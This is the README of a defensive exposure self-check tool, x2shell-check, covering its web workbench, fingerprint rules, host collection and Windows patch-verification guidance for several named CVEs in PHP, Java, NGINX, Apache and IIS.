# x2shell-check · 服务暴露面自查台

面向开发与运维团队的多服务暴露面自查工具。Rust 程序提供 Web 工作台、授权目标的 HTTP 检查与 Linux 主机采集，Bash 脚本可无参盘点主机。网页和主机证据分开报告，扫描记录保存在 SQLite，无需外部数据库。

| 专项 | 主要核验内容 |
| --- | --- |
| PHP2Shell | PHP 版本、SAPI、会话配置与发行包修复线索 |
| Java4Shell | JVM 映射、构建、CPU 特性与实际生效参数 |
| Nginx2Root | 五个 NGINX CVE、运行映像、配置和 SCTP 线索 |
| Apache2Root | CVE-2026-119618、httpd 与独立 mod_h2 版本、mod_http2 映射和 HTTP/2 线索 |
| NemesIIS | CVE-2026-142748、IIS 与经典 ASP.NET 指纹、CLR 版本、版本核对、可选注入验证 |

新发行包的可执行命令为 `x2shell-check`（Windows 为 `x2shell-check.exe`）。已有配置、数据库与主机报告格式可继续使用。 已发布的 v0.8.0 及更早附件沿用原文件名。当前源码可用 `cargo build --release --locked` 构建新命令。

开发者页面只展示当前扫描，管理员通过独立账号访问历史记录与汇总。支持免密码扫描、可选资产白名单、检测证据展示、主机材料导入和 JSON/CSV 导出；同一目标的最近两份主机材料可按 Web／CLI 范围进行修复前后对比。

## 下载与运行

Web 服务启动后，在扫描页打开「Bash 主机巡检」（`/tools`）即可下载完整版 `x2shell-check.sh` 和独立批量版 `x2shell-batch.sh`。批量部署只需分发 `x2shell-batch.sh`，无参执行即可输出 Java4Shell、Nginx2Root 和 Apache2Root 的 JSON 报告。PHP 核验及网页导入使用 Rust 生成的主机报告。

从 [GitHub Releases](https://github.com/crazyvv/x2shell-check/releases) 下载与系统匹配的程序包：Windows x86_64 使用 ZIP，Linux x86_64 使用 musl 静态构建的 tar.gz。解压后阅读 `START-HERE.txt`，使用同一 Release 的 `SHA256SUMS` 校验文件。

Windows 在 CMD 或 PowerShell 中执行 `.\x2shell-check.exe`，Linux 执行 `./x2shell-check`。两者都支持 Web 服务和 URL 检查，`collect` 主机采集仅支持 Linux。Linux 的 HTTPS 请求需要系统 CA 证书；Windows 如提示缺少运行库，安装微软官方 Visual C++ 2015–2022 Redistributable x64。

```powershell
# Windows：初始化、保存随机管理员密码后启动
./x2shell-check.exe init --allow-anonymous --allow-without-whitelist
./x2shell-check.exe serve
```

```bash
# Linux：初始化、保存随机管理员密码后启动
./x2shell-check init --allow-anonymous --allow-without-whitelist
./x2shell-check serve
```

发布包不包含真实配置或数据库。上述示例显式启用免密码和无白名单扫描，其他配置方式见下文；团队部署仍需配置 HTTPS 反向代理与准确的 public_origin。

## 构建与启动

需要 Rust 稳定版工具链（含 Cargo）、C 编译器和系统 CA 证书。`rust-toolchain.toml` 使用 `stable` 通道；最低要求为 Rust 1.91（见 `Cargo.toml` 的 `rust-version`），支持 1.91.1 及满足要求的更新稳定版。使用已安装的兼容工具链时，可用 `cargo +1.91.1 build --release --locked -j 4` 显式选择版本。SQLite 由 Cargo 编译，TLS 使用 rustls 和系统根证书。

```bash
cargo build --release --locked -j 4
./target/release/x2shell-check init
# 保存终端显示的随机 admin 密码，编辑 config.json 中的资产范围
./target/release/x2shell-check serve
```

需要更小的可执行文件时，可以使用体积优化配置：

```bash
cargo build --profile release-small --locked -j 4
./target/release-small/x2shell-check --version
```

该配置沿用 Release 的符号裁剪，启用体积优化和完整 LTO，编译可能更慢。遇到 Rust panic 时进程会直接退出。Windows 产物位于 `target/release-small/x2shell-check.exe`。

默认监听 `127.0.0.1:8080`。默认普通账号通过 Basic 认证登录；启用免密码后使用浏览器独立会话。管理员入口始终使用独立账号密码。`init` 不覆盖已有配置；配置权限为 600，密码使用 PBKDF2-SHA256（260000 次迭代），不存明文密码。不要将配置、报告和数据库提交到 Git。

初始化的 `allowed_networks` 为空，默认拒绝全部扫描。修改配置时保留 `users`、`database` 等其他字段。例如：

```json
{
  "public_origin": "http://127.0.0.1:8080",
  "allowed_networks": ["10.20.0.0/16"],
  "allowed_domains": ["your-company.example"],
  "allowed_ports": [80, 443, 8080, 8443]
}
```

替换为实际授权资产，不要照搬示例。网段必须使用严格 CIDR 网络地址（`10.20.0.0/16`，不能写 `10.20.1.1/16`）。域名限制非空时，域名必须匹配该域或子域，且**全部 DNS 地址**必须处于资产网段。IP 输入按网段控制。回环、链路本地、组播、IPv4 映射 IPv6、已列入规则的云元数据地址等始终拒绝；不会因配置宽泛网段而放开。

新增账号、修改监听地址或使用独立状态目录：

```bash
./target/release/x2shell-check add-user --user developer01
./target/release/x2shell-check init --config /path/to/existing-state-directory/config.json
./target/release/x2shell-check serve --config /path/to/existing-state-directory/config.json --bind 127.0.0.1 --port 8080
```

账号、范围、端口和 public_origin 的修改在重启后生效。数据库相对路径以配置文件所在目录为基准。默认 `data/selfcheck.sqlite3`，使用 SQLite WAL。运行中备份请使用 SQLite backup API，不要仅复制主数据库文件。

## 免密码与无白名单配置

新建配置可直接启用两个选项：

```bash
./target/release/x2shell-check init --allow-anonymous --allow-without-whitelist
./target/release/x2shell-check serve
```

也可将 `config.open.example.json` 复制为 `config.json` 后启动（已有配置请先备份）。

已有配置在 `config.json` 中设置以下字段，然后重启；保留 `public_origin`、`database` 等其他字段：

```json
{
  "allow_anonymous": true,
  "allow_without_whitelist": true,
  "users": {},
  "allowed_networks": [],
  "allowed_domains": [],
  "allowed_ports": []
}
```

`allow_anonymous` 启用后，开发者无需输入密码，每个浏览器会话由服务端随机 Cookie 分配独立 `visitor:` 身份。任务、材料与请求额度按身份隔离。`allow_without_whitelist` 启用后，空网段列表表示不限网段，空端口列表表示不限端口；空域名列表一直表示不限域名。**非空的列表仍会限制目标**。使用 `--allow-without-whitelist` 初始化时，网段、域名、端口列表均为空。

两个开关独立，默认均为 `false`；未启用时需要普通账号认证及资产范围配置。特殊地址拒绝、逐跳地址校验、TLS、Host/Origin 校验和任务限额在这两种模式下仍然生效。

## 开发者页面与管理员历史

开发者页面 `/` 不加载历史列表，只展示本标签页当前扫描。新提交替换可见结果；刷新页面可通过 sessionStorage 恢复本次任务 ID。页面不保存管理员密码或会话令牌，令牌在 HttpOnly Cookie 中；直接请求任务详情或导出时，服务端仍校验归属。普通 `/api/jobs` 接口最多返回本身份最新一条记录。

所有历史结果仍写入 SQLite，管理员访问 `/admin` 登录后可以查看全站汇总、搜索目标 URL/访问者标识/任务 ID、分页查看全部历史、展开证据并导出。普通扫描会话与管理员登录是两套独立权限，启用免密码扫描不会放开后台。

管理员设置页按“访问与检测边界、PHP2Shell、Java4Shell、Nginx2Root、Apache2Root、NemesIIS、通用主机采集”分组；网段、域名、端口白名单和高级字段仍在同一页的在线 JSON 中编辑。

### 管理员账号

在服务器终端创建管理员：

```bash
./target/release/x2shell-check add-admin --user admin
# 如需多个管理员，每人建立独立账号
./target/release/x2shell-check add-admin --user security02
# 保存各自随机密码，重启服务后访问 /admin
```

命令默认读取 `config.json`，自定义路径可加 `--config /path/to/config.json`。只增加 `admins` 中的 PBKDF2 密码哈希，不修改既有账号或数据库、不覆盖已有同名管理员。管理员权限只由 `admins` 配置决定，`users` 中名为 admin 的普通账号不具有管理员权限；没有配置管理员时，后台始终拒绝登录。

新执行 `init` 会同时生成首个管理员，账号由 `--user` 指定（默认 admin）。即使启用 `--allow-anonymous`，也会在终端显示独立管理员登录所需的随机密码；务必保存。`init` 还会在配置文件旁生成 `nemes-versions.txt` 版本核对模板，并把 `nemes_poc.versions_file` 指向它；已有同名文件不会被覆盖。同一命令会把 51 条默认 WinSxS 候选写入 `nemes_poc.winsxs`。`config.open.example.json` 提供免密码、无白名单扫描配置，默认同样指向仓库内的 `nemes-versions.txt`，但不包含可用管理员密码，复制后仍须执行 add-admin。

### 后台结果筛选、排序与删除

- “只看某个检测结论”支持全部已有结论。多目标任务只展示命中结论的目标，并显示本次扫描原有结果数；JSON/CSV 导出沿用所选结论。搜索目标时，关键字与结论需在同一个目标结果上匹配。
- 排序支持最新优先、最早优先、结果优先复核、结果反向排序。结果排序按**整次扫描中最高复核级别**排列：疑似受影响 → 无法完成检测 → 无法判断 → PHP 特征版本未知 → 疑似使用 PHP → 达到修复基线待核验 → 未发现 PHP 特征；无结果的任务置后，同级按时间倒序。这个顺序是复核优先级，不是漏洞成立证明。
- 每次扫描提供“删除本次扫描”按钮。确认框明确提示整次扫描的结果数量；即使当前筛选只显示其中部分目标，删除也会移除该次扫描的全部结果。
- 排队/执行中的任务不允许删除。删除与管理员审计在同一事务中提交；其他扫描、独立主机材料和审计记录保留。删除后刷新列表和全站汇总，最后一页空出时自动回到有效页。

管理员接口增加 `GET /api/admin/jobs?verdict=<检测结论>&sort=risk_desc`，sort 也可为 `newest`、`oldest`、`risk_asc`。详情与导出可带相同 verdict 参数。删除接口为 `POST /api/admin/jobs/<id>/delete`，JSON 请求体 `{ "confirm": true }`，仍需管理员 Cookie、正确 Origin 和 X-Requested-With。普通访客不能调用删除接口。

### 会话与数据隔离

免密码模式识别的是**浏览器会话，不是员工实名**。不同浏览器配置/无痕窗口独立隔离；同一浏览器配置内的标签页共享访问身份，但各标签页只显示自己的当前任务。如需按员工身份严格区分，请使用个人账号模式或独立浏览器配置，不要共享浏览器会话。

访客 Cookie 为浏览器会话 Cookie，服务端最长有效 7 天；关闭会话、清除 Cookie 或过期后，旧结果只能由管理员查阅。管理员登录有效 8 小时，可主动退出；退出会撤销数据库令牌，删除管理员或更换其密码哈希并重启也会让其旧登录失效。Cookie 为 HttpOnly、SameSite=Strict，HTTPS public_origin 下设置 Secure。数据库仅保存令牌哈希。管理员登录具有失败次数限制，登录、查询、导出、退出有审计记录。

任务、主机材料、审计和会话保存在数据库中。数据库和配置文件应纳入访问保护与备份；数据库没有自动清理功能，应按团队要求制定保留策略。

## 扫描功能

- 普通扫描页仅展示当前标签页提交的任务；免密码访问按浏览器会话隔离，密码访问按个人账号隔离。任务与材料持久保存至 SQLite。
- `/admin` 为独立账号密码保护的历史与汇总页，支持搜索、分页、详情与 JSON/CSV 导出；管理员操作写入 `audit`。
- 一次 1–50 行目标，去重，默认 HTTPS，支持域名、IP、端口、完整 URL、IPv6 URL、CIDR、IP 段与裸 IP × 端口展开（展开后最多 2048 个）；兼容 `erp_api.example.com` 等带下划线的实际主机名，仍须能被扫描节点 DNS 解析。
- 后台最多 4 个任务运行，最多 8 个待完成任务，每人最多 2 个；任务内目标串行，间隔至少 0.5 秒。每账号每分钟最多 120 个入站请求，同一客户端每分钟 12 次失败认证后暂时拒绝。
- HTTP 头、PHPSESSID 名称、页面 `.php` 引用作为证据；Cookie 值不进入结果；仅从 PHP 专属版本声明提取 PHP 版本。
- 每次请求及每个重定向重新校验全部 DNS 结果，再固定已验证的 IP 连接；保留原域名 Host 和 TLS SNI，不使用环境 HTTP 代理，不跳过 TLS 校验。最多 4 次请求，正文最多保留 128 KiB。
- JSON/CSV 导出；CSV 单元格对公式前缀进行中和。服务重启时将旧的 queued/running 任务标记为 interrupted。
- 主机材料 JSON 导入保留“开发者提交，未经独立核验”标记，不提升远程检测结论。

## 管理员后台维护特征库

登录 `/admin` 后使用“网站特征库维护”，可筛选和选择规则，编辑单条 JSON、新增、启用/禁用、删除自定义项，也可修改完整 JSON 和特征库版本。

1. 单条编辑后点击“应用单条修改到草稿”。
2. 点击“校验草稿”，检查 JSON、规则 ID、正则和资源限制。
3. 点击“保存并立即启用”。只有保存才会改变当前规则；不需要重启。

保存后的规则与修订号持久化到 SQLite，重启后恢复，并优先于 `fingerprint_file` 启动文件。初次没有后台保存记录时，加载启动文件或内置库。后台不会改写原 JSON 文件；要采用更新后的文件，可在完整 JSON 中粘贴并校验保存。本机采集器仍使用所在机器上的文件，可复制后台完整 JSON 作为 `--fingerprints` 文件。数据库、规则和审计应一起备份。

多管理员保存使用修订号检查，发现冲突返回提示并保留草稿；备份草稿、重新加载后合并再保存。保存与审计写入同一事务，失败时保留原规则。已提交的任务持有原规则快照，只有新提交的任务使用更新，历史结果不会重判。“将内置库加载为草稿”也须保存才生效。

管理接口仅允许独立管理员会话：`GET /api/admin/fingerprints`、`POST /api/admin/fingerprints/validate`、`POST /api/admin/fingerprints/save`。POST 沿用 Origin 与请求格式检查；提交 `document` JSON 文本，保存另需读取时的 `revision`，冲突返回 409。普通扫描会话不能维护规则。

“证据与下一步”将版本声明与直接响应头单独展示：等宽粗体突出 PHP 版本，红色标记版本风险线索，琥珀色提示受阻/待核验状态，蓝色强调产品名称和命中位置，并单列下一步。颜色同时配有文字含义；达到上游基线仍显示待核验，所有目标和证据均以文本渲染。

## 可配置的网站特征库

扫描结果可展示 CMS/商城、框架、运行时声明、静态生成器、托管平台、Web 中间件、CDN/WAF 和挑战页等特征。内置 63 条规则，除原有 PHP、Node.js 和基础设施特征外，增加 Jenkins、Keycloak、Jira、Confluence、Artifactory、Elasticsearch、Solr、Gerrit、PingFederate、Spring、Tomcat 和 WildFly/JBoss/Undertow 等 Java 产品线索。

匹配仅使用已经取得的响应头、Cookie **名称**、generator 标签、标题、资源路径及有限正文；不会请求额外路径、登录页或外部资源。每个命中保留规则 ID、表达式、来源 URL、证据位置、资源来源和可信度。页面、管理员历史、JSON/CSV 导出和本机端口 Web 观测均展示这些信息；结果记录特征库版本、有效规则数和内容 SHA-256，已有历史不因修改规则而重判。

产品特征是线索：CMS/框架版本不当作 PHP 版本；第三方资源单独标为外部引用，不据此推断当前站点运行 PHP。Next.js 等也可能来自静态导出；CDN、WAF 或托管平台命中不代表没有 PHP 后端或已修复。明确的挑战页线索使检测保持“无法完成检测”，保留命中依据，不自动绕过或继续跳转。普通 CDN 特征不会单独认定为受阻。

Java 产品命中只生成 `java4shell.status=java_product_hint`，不会从网页推断 JVM build、HotSpot/OpenJ9、CPU 指令集、启动参数或漏洞可利用性。HTTP 扫描不会为 Java4Shell 增加请求，不发送畸形 Base64，也不运行 PoC。完整判据、版本边界与来源见 [Java4Shell 防守核验](docs/java4shell-review.md)。

### 使用自己的规则文件

特征文件采用 UTF-8 JSON。在服务器 `config.json` 中设置以下字段，保留其他字段并重启服务。相对路径以该配置文件所在目录为基准：

```json
{
  "fingerprint_file": "fingerprints.json"
}
```

不设置或设为 `null` 时使用内置库。可先复制 `fingerprints.example.json` 作为扩展示例；也可导出完整库后编辑：

```bash
x2shell-check fingerprints export --output fingerprints.json
x2shell-check fingerprints validate --file fingerprints.json
```

导出不会覆盖已有文件。校验检查 schema、ID、正则、字段和资源上限；文件缺失或规则错误会阻止服务启动，避免静默使用其他规则。尚无后台保存记录时，文件修改后须重启服务；后台保存后以数据库规则为准。单次任务使用同一份已加载规则。

也可显式指定文件（这里相对路径以当前终端目录为基准），作为启动文件或覆盖单次 check 的规则（已有后台保存时，服务仍优先使用数据库规则）：

```bash
x2shell-check serve --config config.json --fingerprints fingerprints.json
x2shell-check check https://app.example.com/ --config config.json --fingerprints fingerprints.json --json
x2shell-check collect --middleware --ports --web-probe --fingerprints fingerprints.json > host-report.json
```

本机采集的 `collector.options.example.json` 也支持 `fingerprint_file`，相对路径以采集器选项文件所在目录为基准；该文件需要放在被采集的机器上。命令行文件优先于选项文件。仅响应头模式不会匹配未取得的页面正文、generator、标题或资源路径。

### 规则格式

下面是一份完整的扩展文件，要求响应头和 Cookie 名称同时命中：

```json
{
  "schema": "php-selfcheck-fingerprints/v1",
  "version": "company-1",
  "mode": "extend",
  "disabled_rules": [],
  "rules": [
    {
      "id": "company-php-app",
      "name": "公司 PHP 应用",
      "category": "framework",
      "runtime": "php",
      "confidence": "low",
      "all": [
        { "source": "header", "header": "x-company-app", "pattern": "(?i)^erp$" },
        { "source": "cookie_name", "pattern": "^company_session$" }
      ],
      "any": [],
      "advice": "应用特征命中，实际 PHP 版本和补丁仍需核验。"
    }
  ]
}
```

- `mode: "extend"` 保留内置库；相同 ID 覆盖原规则，新 ID 追加。`disabled_rules` 按 ID 禁用规则，未知/重复 ID 报错。先覆盖、追加，再禁用。
- `mode: "replace"` 完全采用文件中的规则；可用空 `rules` 关闭技术特征匹配，`disabled_rules` 在两种模式下均按 ID 禁用规则。PHP 专属版本声明和漏洞基线检查独立运行，不能由特征库替换或关闭。
- `all` 中所有条件均须命中；`any` 非空时至少命中一个。两者同时存在时都需满足，至少提供一个条件。
- `source` 支持 `header`、`cookie_name`、`meta_generator`、`title`、`resource_path`、`body`。`header` 条件必须提供头名称；Cookie 和认证敏感头禁止作为 header 匹配，以免读取其值。Cookie 仅匹配名称，不匹配或保存值。
- `pattern` 使用 Rust regex 语法，默认区分大小写，可加 `(?i)`。不支持反向引用或环视。`resource_path` 匹配已引用资源的路径，不包含查询和片段；`same_origin` 默认 `true`，设为 `false` 可记录外部资源引用，但不请求资源，也不把外部引用当作当前站点运行时证明。
- 仅 `header` 和 `meta_generator` 可用 `(?P<version>...)` 捕获产品自己的版本声明；冲突会显式显示，不能把资源文件名、CMS 版本或自定义捕获结果加入 PHP 漏洞版本判定。
- `category` 可选 `cms`、`framework`、`runtime`、`static_generator`、`hosted_platform`、`hosting`、`web_server`、`cdn`、`waf`、`challenge`；`runtime` 可选 `php`、`nodejs`、`static`、`unknown`；`confidence` 为 `low` 或 `medium`，都不是已核实结论。

库文件最多 512 KiB，有效规则最多 256 条，每条 1–16 个条件；表达式最多 4096 字节并限制编译规模。最多输出 64 个命中、每项 8 条证据；表达式展示超过 256 字符会截断并标记，完整规则保留在文件中。正文沿用扫描的 128 KiB 上限，本机端口观测最多 16 KiB；仅解析最多 256 个相关标签，较长/复杂页面可能漏识别。规则与说明会出现在命中结果中，请勿把密码或密钥写入特征库。

内置覆盖参考 [spcaeo/php2shell-check](https://github.com/spcaeo/php2shell-check)，Rust 匹配引擎及配置格式在本项目实现，MIT 许可与来源见 `THIRD_PARTY_NOTICES.md`。

## 轻量扫描与 CI 命令

扫描页可勾选“仅检查响应头”，只发送 HEAD；收到 405/501 才回退 GET，回退请求也不读取正文。此模式不跟随跳转、不进行页面特征分析或 multipart POST，隐藏版本时保持未知。每次请求仍校验资产范围、重新解析 DNS 并固定已校验的 IP，保持 TLS 验证。

服务端 `config.json` 可设置 `"headers_only": true` 并重启，为全部扫描强制启用此模式；开发者无法通过取消勾选覆盖管理员设置。默认 `false`，开发者可按次选择。API 提交 `POST /api/scan` 时可附 `"headers_only": true`，结果记录 `scan_mode`；轻量模式还记录 HEAD/GET 请求方法和状态。

命令行检查复用相同的资产范围及检测规则，不启动 Web 服务、不写入扫描历史：

```bash
./target/release/x2shell-check check https://app.example.com/ --config config.json --json
./target/release/x2shell-check check https://app.example.com/ --config config.json --headers-only --json
```

命令读取已初始化的配置，范围限制与 Web 扫描一致；目标可不写协议，默认 HTTPS。退出码用于 CI：

| 退出码 | JSON patch_status | 含义 |
| --- | --- | --- |
| 0 | `ok` | 声明的正式版本达到上游修复基线，实际实例和回补情况仍待核验 |
| 1 | `potentially_vulnerable` | 版本命中疑似受影响范围，不代表漏洞已确认 |
| 2 | 无检测结果 | 参数或配置错误 |
| 3 | `unknown` | 版本未知、声明冲突、规则未覆盖、范围拒绝或传输失败 |

版本保留完整原值，RC、alpha、beta、dev 等预发布声明不会按正式修复版判断。发行版后缀会保留，但不会仅凭后缀断定已回补。出现多个不同声明时保留“无法判断”；若其中包含疑似受影响版本，`version_warnings` 和复核优先级会保留风险提示。

## 主机采集

把匹配目标机器操作系统和架构的二进制拷贝到目标 Linux 主机，以普通账号执行：

```bash
x2shell-check collect > host-report.json
```

默认读取可见进程名称、可执行文件路径和 PHP 包信息，**不执行 PHP 命令**，不自动上传。通过 Web 界面关联业务 URL 并导入报告。采集与命令查询有数量、时间和输出上限；权限不足时保留未知。报告按网页上传限制控制体积，过大时优先省略原始命令输出等条目，在 `report_limits` 记录省略数量，页面提示结果不完整。

### Windows 本机自查 NemesIIS（CVE-2026-142748、CVE-2026-105519、CVE-2026-145705）

**Windows x64 纯图形独立版 / Standalone desktop app**  ·  [界面预览 / Screenshots](design/nemes-local/README.md)

Defender 发现威胁时，请停止运行和分发，保留隔离，核对保护历史记录中的威胁名称、受影响文件和处置状态。如程序已运行，请按组织应急流程隔离主机并交安全团队复核。不要添加排除项或还原可疑文件。文件摘要匹配或其他主机扫描无告警都不能排除风险。

If Defender detects a threat, stop execution and distribution. Preserve quarantine and record the threat name, affected files and action status from Protection History. If the file ran, isolate the host under your incident response procedure and contact your security team. Do not restore the file or add exclusions. A matching digest or a negative scan elsewhere cannot rule out risk.

**当前公开版 EXE 没有 Authenticode 签名。** 若 SmartScreen 提示无法识别的应用，请暂停运行，核对发布来源和可信渠道取得的 SHA-256，交安全团队复核。哈希一致无法证明发布者身份。请保留现有安全策略。

**The public EXE lacks an Authenticode signature.** If SmartScreen flags the app, stop and ask your security team to verify its origin and compare SHA-256 against a trusted reference. A matching hash cannot establish publisher identity. Keep existing protections enabled.

下载 [NemesIIS Local](https://github.com/crazyvv/x2shell-check/releases?q=nemes-local) 的 Windows x64 ZIP，解压到网站目录以外、可写且限制访问的本机固定盘目录。**双击 `IIS-check.exe`**，选择回溯天数（7、14、30 或 90 天，默认 30 天），点击**开始扫描**或按 Enter。独立版仅提供图形界面，扫描全程离线，无需 PowerShell。

Download the Windows x64 ZIP from [NemesIIS Local](https://github.com/crazyvv/x2shell-check/releases?q=nemes-local). Extract it to a restricted, writable folder on a fixed local drive outside the web root. **Double-click `IIS-check.exe`**, choose 7, 14, 30 or 90 days (default 30), then select **Start scan** or press Enter. The standalone GUI scans offline without PowerShell.

### 2.9.5 多来源日志与 HTTP.sys / Multi-source logs and HTTP.sys

两项修复都缺失时，“修复方案”只列一个可同时覆盖两项的 Windows 累积更新。表中列出各系统可合并的基线，前置包、独立 .NET 包和热补丁适用性另行核对。安装登记、系统版本和重启要求均核实后，不再推荐旧包。旧包单独安装不能证明已修复 IIS。

When both fixes are missing, Remediation lists one cumulative Windows update for the pair. Verify prerequisites, separate .NET packages and hotpatch eligibility independently. A verified successor covers the earlier fix. The earlier package alone does not establish IIS coverage.

| 系统 / System | Build | 较早修复 / Earlier fix | 合并推荐 / One cumulative update | 已核实后继包 / Verified successor |
| --- | --- | --- | --- | --- |
| Server 2016 / Windows 10 1607 | 14393 | KB5134786 · 内置 .NET | [KB5143581](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=4f10afd9-b74f-4bf2-a41c-bba78b7188f6) | — |
| Server 2019 / Windows 10 1809 | 17763 | KB5134640 · HTTP.sys | [KB5143582](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=2d034742-616e-4b29-a796-d9df05571ffc) | — |
| Windows 10 21H2 / 22H2 | 19044 / 19045 | KB5134642 · HTTP.sys | [KB5143583](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=de28e479-3857-4d92-9d23-b18b19bc5636) | — |
| Server 2022 | 20348 | KB5133464 · HTTP.sys | [KB5143584](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=ea3a07d7-bf65-446d-a279-853c8a95f403) | — |
| Server 2025 | 26100 | KB5134635 · HTTP.sys | [KB5143580](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=816c90aa-8479-4090-a723-118af930a5aa) | — |
| Windows 11 24H2 / 25H2 / 26H2 | 26100 / 26200 / 26300 | KB5135566 · HTTP.sys | [KB5143579](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=9259271a-14af-4150-9684-a51836592851) | [KB5143899](https://support.microsoft.com/help/5143899) |
| Windows 11 26H1 | 28000 | KB5135564 · HTTP.sys | [KB5143578](https://support.microsoft.com/help/5143578) | [KB5143901](https://www.catalog.update.microsoft.com/ScopedViewInline.aspx?updateid=8832a53e-2f6a-4f7b-9694-c8d33ad14e5f) |

Build 14393 未列入 HTTP.sys（CVE-2026-145705）受影响产品。该行合并的是 IIS（CVE-2026-105519）和内置 .NET（CVE-2026-142748）。若 .NET 4.8 也缺修复，仍需 KB5137295。其他行合并 IIS 和 HTTP.sys。无 IIS 时仍须独立核对 HTTP.sys。Windows 10 还需确认 LTSC 或 ESU 等适用条件。

On Build 14393, KB5143581 combines IIS and in-box .NET fixes. Check KB5137295 separately for .NET 4.8. HTTP.sys is outside the affected products for that build. All other rows combine IIS and HTTP.sys. Check HTTP.sys even without IIS. Verify Windows 10 servicing eligibility, including LTSC or ESU where applicable.

`Decision.CombinedUpdate` 记录本次合并推荐的 KB、覆盖的旧 KB 和两个 CVE。缺项以 `Decision.Plan.MissingKBs` 为准。仅在 HTTP.sys 确认缺少目标更新时，汇总和 CSV 才填写 `HTTP.sys推荐KB` / `EN_HttpSysTargetKB`。完整目标保留在 `Decision.HttpSys.TargetKB`。

`Decision.CombinedUpdate` identifies the single recommended update, earlier KB and both CVEs. Use `Decision.Plan.MissingKBs` for installation. Summary and CSV show a target only for a confirmed missing HTTP.sys fix. The servicing target remains available in `Decision.HttpSys.TargetKB`.

在 **日志分析** 中选择仅属于本机的 WAF 或代理日志，再扫描。命令行可用 `--hunt-logs` 或 PowerShell 的 `-HuntLogs`。文件使用 UTF-8，可读取 W3C、CSV、JSON、JSONL 和单流 GZ。查看 `Hunt.Timeline`、`Hunt.Sources` 和每项的 `ResponseZh`。来源及站点代号仅在当前报告内有效。拦截、孤立的 206、ViewState 异常和自定义情报命中均不能单独证明利用成功。

Use **Log analysis** to select authorized exports scoped to the host. Rescan before exporting. Supply local logs through `--hunt-logs` or `-HuntLogs` in PowerShell. Review `Hunt.Timeline`, `Hunt.Sources` and `ResponseEn`. Aliases apply to one run only. A blocked request, partial response, ViewState anomaly or indicator match alone cannot establish compromise.

[MSRC](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-145705) · [Front Door WAF](https://learn.microsoft.com/en-us/azure/web-application-firewall/afds/waf-front-door-drs)

### 系统要求与补丁范围 / System requirements and patch coverage

**Windows Server 2008、2008 R2、2012 和 2012 R2 无法运行此桌面程序。** 程序在选择显示模式前就需要较新的 Windows API，无 GPU 时使用的 Win32 窗口也受此限制。2.8.8 独立版移除了对 Windows ICU 的静态导入。仍需在实际 Server 2016 主机上验证启动和下载。

**The desktop app cannot run on Windows Server 2008, 2008 R2, 2012 or 2012 R2.** It requires newer Windows APIs before selecting a display mode. This limitation also applies to the Win32 window used without a GPU. The 2.8.8 standalone build removes static Windows ICU imports. Startup and downloads still require verification on an actual Server 2016 host.

对这四个旧系统，三项 CVE 均无已核实的适用 KB 或修复版本基线。**缺少基线不能证明系统安全。** 即使能通过其他工具读取组件版本，也不能套用较新系统的 KB 或版本号判定已修复。请限制对外暴露，核实应用依赖并安排迁移。

For all three CVEs, these four releases lack verified applicable KBs and fixed-version baselines. **A missing baseline does not establish safety.** Even if another tool can collect component versions, KBs and version thresholds for newer systems cannot verify remediation. Limit exposure, review application dependencies and plan migration.

[Windows API](https://learn.microsoft.com/windows/win32/api/winuser/nf-winuser-getdpiforwindow) · [ICU](https://learn.microsoft.com/windows/win32/intl/international-components-for-unicode--icu-) · [微软更新清单 / MSRC](https://api.msrc.microsoft.com/cvrf/v3.0/cvrf/2026-Dec) · [支持周期 / Servicing dates](https://learn.microsoft.com/windows-server/get-started/extended-security-updates-overview)

### 2.9.5 本机复验 / Verify remediation

Windows 更新事件 20 或 Setup 日志中的组件维护事件 3 表示当次安装失败。请以管理员身份复扫，在“修复方案”和“补丁生效时间线”按 KB 核对。对常规更新，若同一 KB 随后安装成功（事件 19），当前仍登记为已安装，安装完成后已整机重启且系统或组件版本达标，无需因历史失败重装。

Windows Update event 20 or Servicing event 3 in the Setup log records a failed attempt. Rescan as administrator. Check the KB in Remediation and the Patch timeline. For a regular update, look for later success (event 19) for the same KB. No reinstall is needed if that KB remains installed, Windows rebooted after installation and the OS or component meets the version baseline.

看到“已安装，生效待确认”时，请留意事件 43 只表示安装开始。缺少本轮事件 19 时，请按同一 KB 核对 CBS 的精确安装时间（仅限已安装的包），或 Setup 中确认安装成功的组件维护事件 2。完成时间须与 QFE 登记日期在本地同一天，早于本次启动。如有失败或重试，完成时间还须晚于最近的失败和重试开始时间。还须确认采集完整、记录顺序无冲突且无待重启标志。仅有同日日期无法确认先后顺序。

Event 43 only records the start of an attempt. If event 19 is missing, check the exact installation time of a package marked installed in CBS or Servicing event 2 confirming installation in Setup. The evidence must match the same KB and local QFE date. Completion must precede boot and follow any failure or retry start. Records must be complete and consistent, with no pending reboot flags. A date alone cannot prove same-day order.

若最新尝试失败、更新已卸载或回退，或记录相互矛盾，请按时间和错误码核对更新历史及 CBS.log。确认待重启时，在维护窗口整机重启并复扫。排除失败原因、补齐必要前置包后，仅在确认仍缺少适用修复且无生效的替代更新时，才重新安装经核验的适用包。请勿仅为消除黄色提示重复安装或重启。

If the latest attempt failed, the update was removed or rolled back, or records conflict, check the time and error code in update history and CBS.log. If a restart is required, reboot Windows in a maintenance window and rescan. Resolve the cause and install missing prerequisites. Reinstall a verified, applicable package only if the fix is still missing and no active successor covers it. Do not reinstall or reboot solely to clear a yellow status.

如果已安装的累积更新仍显示“待核实”，请用本版重新扫描，查看“补丁生效时间线”。当更新成功事件早于本次启动日、间隔超过 5 分钟，且安装登记日期与该 KB 的成功记录相符时，程序会按较早启动事件 12 自身的时间核对记录顺序，再用 WMI 的最近启动时间判断更新是否生效。已核实覆盖的补丁无需重复安装。入侵线索仍须单独核对。

If an installed cumulative update still shows “Needs review”, rescan with this version and check the update timeline. When the registered KB succeeded before the current boot day, more than five minutes before boot, and the registration date agrees with that history, the checker compares an earlier event 12 with its own timestamp. It uses the last boot time from WMI to verify activation. A verified cumulative update covers the earlier fix. Review intrusion indicators separately.

程序以当前权限打开，等待操作。点击“开始扫描”或在就绪窗口按 Enter 运行深度扫描。需要提权时，Windows 会请求确认。取消授权或管理员进程启动失败时，原窗口保留。管理员进程启动成功后，原窗口自动退出，管理员窗口按所选回溯天数继续扫描。

